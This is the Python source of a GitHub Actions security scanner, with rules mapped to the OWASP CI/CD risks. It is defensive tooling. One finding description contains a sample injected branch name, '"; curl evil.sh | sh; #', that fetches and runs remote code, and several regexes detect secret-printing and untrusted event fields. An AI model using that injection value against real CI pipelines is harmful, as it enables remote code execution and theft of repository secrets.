"""GitHub Actions workflow security rules (OWASP Top 10 CI/CD Security Risks references).

Rules look at one workflow at a time, except CG-GHA-013 (missing security scanning), which
considers every workflow in the scan together: scanners are often in a separate workflow.
"""

from __future__ import annotations

import re

import yaml

from app.models.enums import ArtifactKind, Severity
from app.scanners.base import NormalizedFinding, ScanFile
from app.scanners.builtin.gitlab_ci import _PIPE_TO_SHELL, _SECRET_KEY, _SECURITY_TEMPLATES, _TLS_OFF, prints_secret
from app.scanners.builtin.yamlutil import line_of, load_all_with_lines

SCANNER = "cloudguard"
CAT = ArtifactKind.GITHUB_ACTIONS

_SHA = re.compile(r"^[0-9a-f]{40}$")
_OFFICIAL_OWNERS = {"actions", "github"}
# Attacker-controlled event fields (issue/PR titles and bodies, branch names, commit messages...).
_UNTRUSTED = re.compile(
    r"\$\{\{\s*("
    r"github\.event\.(issue\.(title|body)|pull_request\.(title|body|head\.ref|head\.label|head\.repo\.default_branch)"
    r"|comment\.body|review\.body|review_comment\.body|discussion\.(title|body)"
    r"|head_commit\.(message|author\.(email|name))|commits\.[^}]*\.(message|author\.(email|name))"
    r"|workflow_run\.(head_branch|head_commit\.message|display_title))"
    r"|github\.head_ref"
    r")[^}]*\}\}"
)
_PR_HEAD_REF = re.compile(r"pull_request\.head\.(sha|ref)|github\.head_ref|refs/pull/|workflow_run\.head_(sha|branch)")
_ECHO_SECRET_EXPR = re.compile(r"(?i)\b(echo|printf|cat)\b[^\n]*\$\{\{\s*secrets\.")
_ECHO_SECRET_ENV = re.compile(r"(?i)\b(echo|printf)\b[^\n]*\$\{?[A-Z0-9_]*(TOKEN|PASSWORD|SECRET|KEY|PASS)[A-Z0-9_]*\}?")
_DEPLOY_CMD = re.compile(r"(?i)(kubectl\s+(apply|set\s+image|rollout)|helm\s+(upgrade|install)|terraform\s+apply|aws\s+ecs\s+update-service|eksctl|serverless\s+deploy)")
_PUBLIC_TRIGGERS = {"pull_request", "pull_request_target", "issue_comment", "issues", "discussion", "discussion_comment", "fork", "watch"}
_STATIC_CLOUD_KEYS = re.compile(r"(?i)^(AWS_ACCESS_KEY_ID|AWS_SECRET_ACCESS_KEY|AZURE_CLIENT_SECRET|GOOGLE_APPLICATION_CREDENTIALS|GCP_SA_KEY)$")


def _f(file, rule_id, severity, title, *, line, description, remediation, resource=None, fix=None, ref=None, evidence=None):
    return NormalizedFinding(
        rule_id=rule_id, scanner=SCANNER, severity=severity, title=title, category=CAT,
        description=description, resource=resource, file_path=file.relative_path, line_number=line,
        remediation=remediation, fix_snippet=fix, evidence=evidence, compliance=[ref] if ref else [],
    )


def triggers(workflow: dict) -> set[str]:
    on = workflow.get("on", workflow.get(True))  # YAML 1.1 reads the bare key `on` as True
    if isinstance(on, str):
        return {on}
    if isinstance(on, list):
        return {str(t) for t in on}
    if isinstance(on, dict):
        return {str(t) for t in on}
    return set()


def _steps(job: dict) -> list[dict]:
    return [s for s in job.get("steps") or [] if isinstance(s, dict)]


def _step_code(step: dict) -> str:
    """Code a step executes: `run`, or the script of actions/github-script."""
    code = step.get("run") if isinstance(step.get("run"), str) else ""
    with_ = step.get("with") if isinstance(step.get("with"), dict) else {}
    if str(step.get("uses", "")).startswith("actions/github-script") and isinstance(with_.get("script"), str):
        code += "\n" + with_["script"]
    return code


def _check_env(file, env, scope: str, findings: list) -> None:
    if not isinstance(env, dict):
        return
    for key, value in env.items():
        if not isinstance(value, str) or not value:
            continue
        if "${{" not in value and _SECRET_KEY.search(str(key)):
            findings.append(
                _f(
                    file, "CG-GHA-006", Severity.CRITICAL, f"Hard-coded secret in env '{key}'", line=line_of(env, key), resource=scope,
                    description="Workflow files are readable by everyone with repository access, and the value stays in Git history.",
                    remediation="Store the value as an encrypted repository or environment secret, reference it as ${{ secrets.NAME }}, and rotate it.",
                    ref="OWASP CICD-SEC-6", evidence=f"{key}: ********", fix=f"{key}: ${{{{ secrets.{str(key).upper()} }}}}",
                )
            )
        elif str(key).upper() == "ACTIONS_ALLOW_UNSECURE_COMMANDS" and value.lower() == "true":
            findings.append(
                _f(
                    file, "CG-GHA-011", Severity.HIGH, "Deprecated insecure workflow commands are enabled", line=line_of(env, key),
                    resource=scope,
                    description="set-env and add-path let any process that writes to the log inject environment variables or PATH entries.",
                    remediation="Remove ACTIONS_ALLOW_UNSECURE_COMMANDS and use $GITHUB_ENV / $GITHUB_PATH files.",
                    ref="OWASP CICD-SEC-4",
                )
            )


def _check_uses(file, uses: str, line, scope: str, findings: list) -> None:
    if uses.startswith("./") or uses.startswith("docker://"):
        if uses.startswith("docker://") and "@sha256:" not in uses:
            findings.append(
                _f(
                    file, "CG-GHA-001", Severity.MEDIUM, f"Docker action '{uses}' is not pinned to a digest", line=line, resource=scope,
                    description="The image can change between runs and executes with access to the job's token and secrets.",
                    remediation="Pin the image by digest.", ref="OWASP CICD-SEC-3", fix=f"uses: {uses.split('@')[0].rsplit(':', 1)[0]}@sha256:<digest>",
                )
            )
        return
    action, _, ref = uses.partition("@")
    if _SHA.match(ref):
        return
    owner = action.split("/", 1)[0].lower()
    official = owner in _OFFICIAL_OWNERS
    findings.append(
        _f(
            file, "CG-GHA-001", Severity.LOW if official else Severity.MEDIUM,
            f"Action '{action}' is pinned to a mutable ref ({ref or 'none'})", line=line, resource=scope,
            description=(
                "Tags and branches can be moved to different code at any time. A compromised or malicious action "
                "runs with the job's GITHUB_TOKEN and every secret the job can read, as in the tj-actions/changed-files incident."
            ),
            remediation="Pin third-party actions to a full commit SHA and let Dependabot or Renovate update them.",
            ref="OWASP CICD-SEC-3", fix=f"uses: {action}@<40-character commit SHA>  # {ref or 'version'}",
        )
    )


def _check_workflow(file: ScanFile, wf: dict, findings: list) -> None:
    trig = triggers(wf)
    privileged_trigger = trig & {"pull_request_target", "workflow_run"}
    public_trigger = trig & _PUBLIC_TRIGGERS
    jobs = wf.get("jobs") if isinstance(wf.get("jobs"), dict) else {}

    _check_env(file, wf.get("env"), "workflow", findings)

    perms = wf.get("permissions")
    if perms == "write-all":
        findings.append(
            _f(
                file, "CG-GHA-004", Severity.HIGH, "Workflow grants the GITHUB_TOKEN write access to everything",
                line=line_of(wf, "permissions"), resource="workflow",
                description="Any step, including third-party actions, can push code, create releases and change repository settings.",
                remediation="Default to read-only and grant write scopes per job only where needed.",
                ref="OWASP CICD-SEC-5", fix="permissions:\n  contents: read",
            )
        )
    elif perms is None and not all(isinstance(j, dict) and "permissions" in j for j in jobs.values()):
        findings.append(
            _f(
                file, "CG-GHA-004", Severity.MEDIUM, "Workflow does not restrict GITHUB_TOKEN permissions", line=1, resource="workflow",
                description=(
                    "Without a permissions block the token gets the repository's default permissions, which are read/write "
                    "in older repositories and organizations."
                ),
                remediation="Add a top-level permissions block with the minimum scopes, and widen them per job only where needed.",
                ref="OWASP CICD-SEC-5", fix="permissions:\n  contents: read",
            )
        )

    for name, job in jobs.items():
        if not isinstance(job, dict):
            continue
        scope = f"job/{name}"
        jline = line_of(jobs, name)
        _check_env(file, job.get("env"), scope, findings)
        if job.get("permissions") == "write-all":
            findings.append(
                _f(
                    file, "CG-GHA-004", Severity.HIGH, f"Job '{name}' grants the GITHUB_TOKEN write access to everything",
                    line=line_of(job, "permissions") or jline, resource=scope,
                    description="Every step in the job can modify the repository and its settings.",
                    remediation="List only the scopes the job needs.", ref="OWASP CICD-SEC-5", fix="permissions:\n  contents: read",
                )
            )

        runs_on = job.get("runs-on")
        runs_on_text = " ".join(runs_on) if isinstance(runs_on, list) else str(runs_on or "")
        if "self-hosted" in runs_on_text and public_trigger:
            findings.append(
                _f(
                    file, "CG-GHA-007", Severity.HIGH, "Self-hosted runner used by a workflow that outsiders can trigger",
                    line=line_of(job, "runs-on") or jline, resource=scope,
                    description=(
                        f"Triggers {', '.join(sorted(public_trigger))} can be started by people outside the organization. "
                        "Code they control can persist on the runner and reach the internal network."
                    ),
                    remediation="Use GitHub-hosted or ephemeral, isolated runners for untrusted triggers, and require approval for outside contributors.",
                    ref="OWASP CICD-SEC-7",
                )
            )

        if isinstance(job.get("uses"), str):  # reusable workflow
            _check_uses(file, job["uses"], line_of(job, "uses") or jline, scope, findings)

        environment = job.get("environment")
        deploys = "deploy" in str(name).lower() or any(_DEPLOY_CMD.search(_step_code(s)) for s in _steps(job))
        if deploys and not environment:
            findings.append(
                _f(
                    file, "CG-GHA-009", Severity.MEDIUM, f"Deployment job '{name}' does not use a protected environment",
                    line=jline, resource=scope,
                    description="Without an environment, deployments skip required reviewers and branch restrictions, and production secrets are available to every branch.",
                    remediation="Add an environment with required reviewers and deployment branch rules, and keep production secrets in that environment.",
                    ref="OWASP CICD-SEC-1", fix=f"{name}:\n  environment: production",
                )
            )

        for step in _steps(job):
            sline = line_of(step)
            label = step.get("name") or step.get("uses") or "run"
            sscope = f"{scope}/{label}"[:200]
            _check_env(file, step.get("env"), sscope, findings)
            uses = step.get("uses")
            with_ = step.get("with") if isinstance(step.get("with"), dict) else {}
            if isinstance(uses, str):
                _check_uses(file, uses, line_of(step, "uses") or sline, sscope, findings)
                if uses.startswith("actions/checkout") and privileged_trigger and _PR_HEAD_REF.search(str(with_.get("ref", ""))):
                    findings.append(
                        _f(
                            file, "CG-GHA-002", Severity.CRITICAL,
                            f"Untrusted pull request code checked out in a privileged {'/'.join(sorted(privileged_trigger))} workflow",
                            line=line_of(with_, "ref") or sline, resource=sscope,
                            description=(
                                "pull_request_target and workflow_run run with repository secrets and a write token. Checking out "
                                "the contributor's code and building or testing it lets anyone with a fork run code with those privileges "
                                "(poisoned pipeline execution)."
                            ),
                            remediation=(
                                "Run builds and tests of pull request code under the pull_request trigger. If pull_request_target is required, "
                                "never check out or execute the head ref, or split the work into an unprivileged workflow and a privileged one."
                            ),
                            ref="OWASP CICD-SEC-4", evidence=f"ref: {with_.get('ref')}",
                        )
                    )
                if uses.split("@")[0].lower() == "aws-actions/configure-aws-credentials" and "aws-access-key-id" in with_:
                    findings.append(
                        _f(
                            file, "CG-GHA-012", Severity.LOW, "Long-lived AWS access keys used instead of OIDC",
                            line=line_of(with_, "aws-access-key-id") or sline, resource=sscope,
                            description="Static keys stored as secrets do not expire and are valid outside GitHub if they leak.",
                            remediation="Use GitHub's OIDC provider with an IAM role restricted to this repository and branch.",
                            ref="OWASP CICD-SEC-6",
                            fix=(
                                "permissions:\n  id-token: write\n  contents: read\n...\n- uses: aws-actions/configure-aws-credentials@<sha>\n"
                                "  with:\n    role-to-assume: arn:aws:iam::<account>:role/github-deploy\n    aws-region: me-central-1"
                            ),
                        )
                    )

            code = _step_code(step)
            if not code:
                continue
            m = _UNTRUSTED.search(code)
            if m:
                findings.append(
                    _f(
                        file, "CG-GHA-003", Severity.HIGH, "Untrusted event data interpolated into a script",
                        line=line_of(step, "run") or line_of(with_, "script") or sline, resource=sscope,
                        description=(
                            "Expressions are substituted into the script before it runs. A pull request title or branch name such as "
                            '`"; curl evil.sh | sh; #` becomes shell code with access to the job\'s secrets and token.'
                        ),
                        remediation="Pass the value through an environment variable and quote it in the script.",
                        ref="OWASP CICD-SEC-4", evidence=m.group(0)[:200],
                        fix=f'env:\n  UNTRUSTED: {m.group(0)}\nrun: echo "$UNTRUSTED"',
                    )
                )
            if prints_secret(code, _ECHO_SECRET_EXPR, _ECHO_SECRET_ENV):
                findings.append(
                    _f(
                        file, "CG-GHA-005", Severity.HIGH, "Secret may be printed to the workflow log", line=line_of(step, "run") or sline,
                        resource=sscope,
                        description="Masking only catches exact values. Encoded, split or transformed secrets appear in logs that many people can read.",
                        remediation="Never print secrets. Pass them to tools through environment variables, files with restricted permissions or stdin.",
                        ref="OWASP CICD-SEC-6",
                    )
                )
            if _PIPE_TO_SHELL.search(code):
                findings.append(
                    _f(
                        file, "CG-GHA-008", Severity.HIGH, "Remote script piped into a shell", line=line_of(step, "run") or sline, resource=sscope,
                        description="The job executes unverified remote code with access to the job's token and secrets.",
                        remediation="Download the script, verify its checksum, then run it, or use a pinned action or image that already contains the tool.",
                        ref="OWASP CICD-SEC-3", evidence=code.strip()[:300],
                    )
                )
            if _TLS_OFF.search(code):
                findings.append(
                    _f(
                        file, "CG-GHA-010", Severity.HIGH, "TLS verification disabled in workflow step", line=line_of(step, "run") or sline,
                        resource=sscope,
                        description="Disabling certificate checks allows man-in-the-middle tampering with downloads or credentials.",
                        remediation="Remove the insecure flag and trust the required CA certificate instead.",
                        evidence=code.strip()[:300],
                    )
                )


def scan_github_actions(files: list[ScanFile]) -> list[NormalizedFinding]:
    findings: list[NormalizedFinding] = []
    texts: list[str] = []
    for file in files:
        text = file.read_text()
        texts.append(text)
        try:
            docs = load_all_with_lines(text)
        except yaml.YAMLError as exc:
            findings.append(
                _f(file, "CG-PARSE-001", Severity.INFO, "File could not be parsed as YAML", line=None,
                   description=str(exc)[:500], remediation="Fix the YAML syntax so the workflow can be assessed.")
            )
            continue
        if docs and isinstance(docs[0], dict):
            _check_workflow(file, docs[0], findings)

    if files:
        combined = "\n".join(texts)
        missing = [label for label, pattern in _SECURITY_TEMPLATES.items() if not pattern.search(combined)]
        if missing:
            findings.append(
                _f(
                    files[0], "CG-GHA-013", Severity.MEDIUM if len(missing) >= 3 else Severity.LOW,
                    f"Workflows are missing security scanning: {', '.join(missing)}", line=1, resource="repository",
                    description="Security testing is not part of the delivery pipeline, so vulnerable code, dependencies, images or secrets can reach production undetected.",
                    remediation="Add the missing scanners to a workflow that runs on pull requests and on the default branch.",
                    ref="OWASP CICD-SEC-1",
                    fix=(
                        "- uses: DibyoGit/cloudguard-auditor/integrations/github@<sha>\n  with:\n    fail-on: high\n"
                        "- uses: github/codeql-action/upload-sarif@<sha>\n  with:\n    sarif_file: cloudguard.sarif"
                    ),
                )
            )
    return findings
